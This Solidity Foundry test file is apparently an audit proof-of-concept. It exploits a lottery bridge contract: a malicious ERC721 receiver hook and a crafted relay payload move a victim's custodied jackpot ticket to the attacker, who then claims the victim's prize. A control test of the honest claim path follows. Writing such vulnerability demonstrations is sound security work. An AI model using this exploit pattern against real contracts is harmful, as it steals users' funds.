// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";
import {Jackpot} from "../../contracts/Jackpot.sol";
import {JackpotLPManager} from "../../contracts/JackpotLPManager.sol";
import {JackpotTicketNFT} from "../../contracts/JackpotTicketNFT.sol";
import {GuaranteedMinimumPayoutCalculator} from "../../contracts/GuaranteedMinimumPayoutCalculator.sol";
import {ScaledEntropyProvider} from "../../contracts/ScaledEntropyProvider.sol";
import {EntropyMock} from "../../contracts/mocks/EntropyMock.sol";
import {USDCMock} from "../../contracts/mocks/USDCMock.sol";
import {JackpotBridgeManager} from "../../contracts/JackpotBridgeManager.sol";
import {IJackpot} from "../../contracts/interfaces/IJackpot.sol";
import {IJackpotLPManager} from "../../contracts/interfaces/IJackpotLPManager.sol";
import {IJackpotTicketNFT} from "../../contracts/interfaces/IJackpotTicketNFT.sol";
import {IScaledEntropyProvider} from "../../contracts/interfaces/IScaledEntropyProvider.sol";
import {IPayoutCalculator} from "../../contracts/interfaces/IPayoutCalculator.sol";
import {FisherYatesRejection} from "../../contracts/lib/FisherYatesWithRejection.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";

/// @notice Attacker-controlled contract. Its onERC721Received pulls exactly the
/// allowance the bridge just granted, so the bridge's exact-USDC-delta check in
/// _bridgeFunds passes while a victim's custodied ticket is moved to this contract.
contract AttackerReceiver {
    IERC20 public immutable usdc;
    address public immutable attacker;
    address public immutable bridge;

    constructor(IERC20 _usdc, address _attacker, address _bridge) {
        usdc = _usdc;
        attacker = _attacker;
        bridge = _bridge;
    }

    // solady calls this on a safeTransferFrom into a contract recipient.
    function onERC721Received(address, address from, uint256, bytes calldata) external returns (bytes4) {
        // `from` is the bridge (the NFT owner being made to transfer the victim's ticket).
        // Pull exactly the allowance the bridge approved to us one line earlier in
        // _bridgeFunds, so the bridge balance drops by exactly claimedAmount.
        uint256 allowance = usdc.allowance(bridge, address(this));
        if (allowance > 0) {
            usdc.transferFrom(bridge, attacker, allowance);
        }
        return this.onERC721Received.selector;
    }

    // Claim the stolen victim ticket on Jackpot (this contract is now ownerOf it).
    function claimOnJackpot(Jackpot jp, uint256 ticketId) external {
        uint256[] memory ids = new uint256[](1);
        ids[0] = ticketId;
        jp.claimWinnings(ids);
    }
}

contract EXTH1Test is Test {
    // ---- system (deployment pattern copied from test/scsi/dos/DOSGas.t.sol) ----
    Jackpot jp;
    JackpotLPManager lpm;
    JackpotTicketNFT nft;
    GuaranteedMinimumPayoutCalculator calc;
    ScaledEntropyProvider sep;
    EntropyMock em;
    USDCMock usdc;
    JackpotBridgeManager bridge;

    address constant PROVIDER = address(0xBEEF);

    // actors
    uint256 victimPk = 0xA11CE;
    uint256 attackerPk = 0xB0B;
    uint256 legitPk = 0xC0DE;
    address victim;
    address attacker;
    address legit;

    bytes32 constant SEED = keccak256("ext-h1-seed");

    function setUp() public {
        victim = vm.addr(victimPk);
        attacker = vm.addr(attackerPk);
        legit = vm.addr(legitPk);
    }

    // Full-system deployment + bridge. Calculator gives tier 1 (bonusball only)
    // and tier 11 (jackpot) positive premium weights so both a cheap attacker
    // ticket and a victim jackpot ticket pay out.
    function _deploy(uint256 lpAmount) internal {
        usdc = new USDCMock(1e30, "USDC", "USDC");
        em = new EntropyMock(1);
        sep = new ScaledEntropyProvider(address(em), PROVIDER);
        jp = new Jackpot(86400, 30, 5, 3e17, 2e17, 65e15, 5e16, 1e16, 1e6, 1e6, 5, 1000000);
        lpm = new JackpotLPManager(IJackpot(address(jp)));
        nft = new JackpotTicketNFT(IJackpot(address(jp)));

        bool[12] memory tiers; // all false: no minimum-payout tiers, pure premium
        uint256[12] memory w;
        w[1] = 1e17; // bonusball-only tier -> cheap winning ticket
        w[11] = 9e17; // jackpot
        calc = new GuaranteedMinimumPayoutCalculator(IJackpot(address(jp)), 1e6, 2e17, tiers, w);

        jp.initialize(
            IERC20(address(usdc)),
            IJackpotLPManager(address(lpm)),
            IJackpotTicketNFT(address(nft)),
            IScaledEntropyProvider(address(sep)),
            IPayoutCalculator(address(calc))
        );
        jp.initializeLPDeposits(1e15);
        usdc.approve(address(jp), type(uint256).max);
        jp.lpDeposit(lpAmount);
        jp.initializeJackpot(block.timestamp + 100);

        bridge = new JackpotBridgeManager(
            IJackpot(address(jp)),
            IJackpotTicketNFT(address(nft)),
            IERC20(address(usdc)),
            "JackpotBridge",
            "1"
        );
        // Fund this test (acting as the cross-chain relayer / payer) and approve the bridge.
        usdc.approve(address(bridge), type(uint256).max);
    }

    // Compute winning numbers exactly as ScaledEntropyProvider would for SEED.
    function _winningNumbers(uint8 bonusballMax)
        internal
        returns (uint8[] memory normals, uint8 bonusball)
    {
        uint256[] memory n = FisherYatesRejection.draw(1, 30, 5, uint256(SEED));
        uint256[] memory b = FisherYatesRejection.draw(1, uint256(bonusballMax), 1, uint256(SEED));
        normals = new uint8[](5);
        for (uint256 i = 0; i < 5; i++) normals[i] = uint8(n[i]);
        bonusball = uint8(b[0]);
    }

    // 5 normals in [1,30] disjoint from the winning normals -> 0 normal matches.
    function _losingNormals(uint8[] memory winning) internal pure returns (uint8[] memory out) {
        out = new uint8[](5);
        uint256 filled;
        for (uint8 v = 1; v <= 30 && filled < 5; v++) {
            bool clash;
            for (uint256 j = 0; j < 5; j++) {
                if (winning[j] == v) {
                    clash = true;
                    break;
                }
            }
            if (!clash) {
                out[filled++] = v;
            }
        }
        require(filled == 5, "no losing normals");
    }

    function _buy(uint8[] memory normals, uint8 bonusball, address recipient)
        internal
        returns (uint256 ticketId)
    {
        IJackpot.Ticket[] memory t = new IJackpot.Ticket[](1);
        t[0] = IJackpot.Ticket(normals, bonusball);
        uint256[] memory ids =
            bridge.buyTickets(t, recipient, new address[](0), new uint256[](0), bytes32(0));
        ticketId = ids[0];
    }

    function _settle() internal {
        vm.warp(block.timestamp + 200);
        vm.deal(address(this), 10 ether);
        jp.runJackpot{value: 1 ether}();
        em.triggerCallback(1, PROVIDER, SEED);
        assertEq(jp.currentDrawingId(), 2, "drawing settled");
    }

    function _sign(uint256 pk, bytes32 digest) internal pure returns (bytes memory sig) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    // Net USDC the claimer actually receives: Jackpot subtracts the referral
    // win-share (referralWinShare = 5e16 in the constructor, snapshotted per
    // drawing) even when there is no referral scheme. This equals the exact
    // claimedAmount the bridge measures.
    function _net(uint256 payout) internal pure returns (uint256) {
        return payout - (payout * 5e16) / 1e18;
    }

    receive() external payable {}

    // =====================================================================
    //  ATTACK: a cheap attacker ticket steals a victim's custodied jackpot
    //  ticket out of the bridge and then claims the victim's prize.
    // =====================================================================
    function test_attack_steals_victim_ticket_and_winnings() public {
        _deploy(1_400_000e6);

        uint8 bbMax = jp.getDrawingState(1).bonusballMax;
        emit log_named_uint("bonusballMax", bbMax);
        (uint8[] memory wn, uint8 wb) = _winningNumbers(bbMax);

        // Victim buys the jackpot combo through the bridge (custodied by bridge).
        uint256 victimTicket = _buy(wn, wb, victim);
        // Attacker buys a cheap bonusball-only ticket through the bridge.
        uint8[] memory attackerNormals = _losingNormals(wn);
        uint256 attackerTicket = _buy(attackerNormals, wb, attacker);

        _settle();

        // Sanity: bridge is the on-chain owner of BOTH tickets; ownership lives
        // only in the ticketOwner mapping.
        assertEq(IERC721(address(nft)).ownerOf(victimTicket), address(bridge), "bridge owns victim NFT");
        assertEq(IERC721(address(nft)).ownerOf(attackerTicket), address(bridge), "bridge owns attacker NFT");
        assertEq(bridge.ticketOwner(victimTicket), victim, "victim recorded");

        // Expected per-ticket payouts from the settled drawing.
        uint256 victimTierPayout = calc.getTierPayout(1, 11); // jackpot tier
        uint256 attackerTierPayout = calc.getTierPayout(1, 1); // bonusball-only tier
        emit log_named_uint("victim jackpot payout", victimTierPayout);
        emit log_named_uint("attacker cheap payout", attackerTierPayout);
        assertGt(victimTierPayout, 0, "victim ticket wins jackpot");
        assertGt(attackerTierPayout, 0, "attacker ticket wins (claimedAmount>0)");

        // Attacker deploys the malicious receiver.
        AttackerReceiver recv = new AttackerReceiver(IERC20(address(usdc)), attacker, address(bridge));

        // Build the malicious relay: approveTo = receiver, to = NFT,
        // data = safeTransferFrom(bridge, receiver, victimTicket).
        JackpotBridgeManager.RelayTxData memory relay = JackpotBridgeManager.RelayTxData({
            approveTo: address(recv),
            to: address(nft),
            data: abi.encodeWithSignature(
                "safeTransferFrom(address,address,uint256)", address(bridge), address(recv), victimTicket
            )
        });

        // Attacker signs the EIP-712 ClaimWinnings over their OWN ticket id + relay.
        uint256[] memory claimIds = new uint256[](1);
        claimIds[0] = attackerTicket;
        bytes32 digest = bridge.createClaimWinningsEIP712Hash(claimIds, relay);
        bytes memory sig = _sign(attackerPk, digest);

        uint256 attackerUsdcBefore = usdc.balanceOf(attacker);

        // Relayer submits the signed claim. This MUST NOT revert: the bridge's
        // exact-USDC-delta check (NotAllFundsBridged) passes because the receiver
        // hook pulls exactly claimedAmount.
        bridge.claimWinnings(claimIds, relay, sig);

        // IMPACT 1: the victim's custodied ticket now belongs to the attacker's contract.
        assertEq(IERC721(address(nft)).ownerOf(victimTicket), address(recv), "victim ticket stolen to attacker contract");
        // ticketOwner mapping is stale (still victim), proving the bridge's records diverged.
        assertEq(bridge.ticketOwner(victimTicket), victim, "ticketOwner still stale-victim");

        // The exact-USDC check passed: the hook pulled exactly claimedAmount (the
        // net cheap-ticket payout) into the attacker's EOA.
        uint256 attackerFromHook = usdc.balanceOf(attacker) - attackerUsdcBefore;
        emit log_named_uint("attacker EOA gained (hook pull = claimedAmount)", attackerFromHook);
        assertEq(attackerFromHook, _net(attackerTierPayout), "hook pulled exactly claimedAmount");

        // IMPACT 2: the attacker's receiver now claims the victim's jackpot on Jackpot
        // (it is the on-chain owner of the stolen ticket).
        recv.claimOnJackpot(jp, victimTicket);
        uint256 recvGained = usdc.balanceOf(address(recv));
        emit log_named_uint("attacker contract gained (victim jackpot)", recvGained);
        assertEq(recvGained, _net(victimTierPayout), "attacker contract received the victim's jackpot");
        assertGt(recvGained, 900_000e6, "victim jackpot is enormous (>900k USDC)");

        // Total value now under attacker control = own cheap claim + victim's jackpot.
        uint256 totalStolen = attackerFromHook + recvGained;
        emit log_named_uint("total attacker-controlled USDC", totalStolen);
        assertEq(totalStolen, _net(attackerTierPayout) + _net(victimTierPayout), "cheap claim + stolen jackpot");

        // IMPACT 3: the victim gets nothing. Their later bridge claim reverts because
        // the bridge no longer owns the NFT (Jackpot.claimWinnings ownerOf check fails).
        assertEq(usdc.balanceOf(victim), 0, "victim received no winnings");
        JackpotBridgeManager.RelayTxData memory victimRelay = JackpotBridgeManager.RelayTxData({
            approveTo: address(0),
            to: address(usdc),
            data: abi.encodeWithSignature("transfer(address,uint256)", victim, victimTierPayout)
        });
        uint256[] memory victimIds = new uint256[](1);
        victimIds[0] = victimTicket;
        bytes32 vDigest = bridge.createClaimWinningsEIP712Hash(victimIds, victimRelay);
        bytes memory vSig = _sign(victimPk, vDigest);
        vm.expectRevert(); // Jackpot: NotTicketOwner (bridge no longer owns it)
        bridge.claimWinnings(victimIds, victimRelay, vSig);
    }

    // =====================================================================
    //  CONTROL: a normal, honest bridge claim works as intended -- the
    //  signer's winnings are bridged (here: transferred) to the chosen
    //  destination, and nothing else moves.
    // =====================================================================
    function test_control_normal_bridge_claim() public {
        _deploy(1_400_000e6);

        uint8 bbMax = jp.getDrawingState(1).bonusballMax;
        (uint8[] memory wn, uint8 wb) = _winningNumbers(bbMax);

        // A legit user buys a (cheap, bonusball-only) winning ticket via the bridge.
        uint8[] memory legitNormals = _losingNormals(wn);
        uint256 legitTicket = _buy(legitNormals, wb, legit);

        _settle();

        uint256 payout = calc.getTierPayout(1, 1);
        assertGt(payout, 0, "legit ticket wins");
        uint256 claimed = _net(payout); // exact USDC the bridge will receive & must move

        // Honest relay: approveTo = 0 (direct transfer route), to = usdc,
        // data = transfer(destination, claimedAmount). This is the documented
        // exact-amount bridging path.
        address dest = address(0xD35717);
        JackpotBridgeManager.RelayTxData memory relay = JackpotBridgeManager.RelayTxData({
            approveTo: address(0),
            to: address(usdc),
            data: abi.encodeWithSignature("transfer(address,uint256)", dest, claimed)
        });
        uint256[] memory ids = new uint256[](1);
        ids[0] = legitTicket;
        bytes32 digest = bridge.createClaimWinningsEIP712Hash(ids, relay);
        bytes memory sig = _sign(legitPk, digest);

        uint256 destBefore = usdc.balanceOf(dest);
        bridge.claimWinnings(ids, relay, sig);

        // The winnings reached the intended destination; the ticket was burned.
        assertEq(usdc.balanceOf(dest) - destBefore, claimed, "winnings bridged to destination");
        assertEq(usdc.balanceOf(address(bridge)), 0, "bridge holds no residual");
        vm.expectRevert();
        IERC721(address(nft)).ownerOf(legitTicket); // burned
    }
}
